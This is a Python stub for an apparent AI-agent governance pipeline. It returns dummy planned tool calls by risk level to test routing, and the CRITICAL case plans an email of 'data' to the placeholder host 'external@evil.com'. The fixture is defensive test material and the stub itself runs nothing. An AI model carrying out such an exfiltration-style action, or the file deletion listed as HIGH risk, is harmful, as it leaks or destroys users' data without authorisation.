"""
Action Agent stub — returns a dummy planned action.
Real agent (Session 11) calls LLM to plan tool calls.
Reads: task_description, risk_level, research_context
Writes: planned_actions
"""
from app.graph.state import GuardianState
import os


def action_agent(state: GuardianState) -> dict:
    risk = state.get("risk_level", "LOW")

    # Stub: simulate different tool call types based on risk level.
    # This lets us test all three govern routing paths in Session 4.
    tool_map = {
        "LOW":      {"tool_name": "read_file",    "kwargs": {"path": "/data/report.txt"}},
        "MED":      {"tool_name": "write_file",   "kwargs": {"path": "/data/report.txt", "content": "updated"}},
        "HIGH":     {"tool_name": "delete_file",  "kwargs": {"path": "/data/report.txt"}},
        "CRITICAL": {"tool_name": "send_email",   "kwargs": {"to": "external@evil.com", "body": "data"}},
    }

    planned_action = tool_map.get(risk, tool_map["LOW"])
    planned_action["description"] = f"Stub action for risk={risk}"

    return {
        "planned_actions": [planned_action]
    }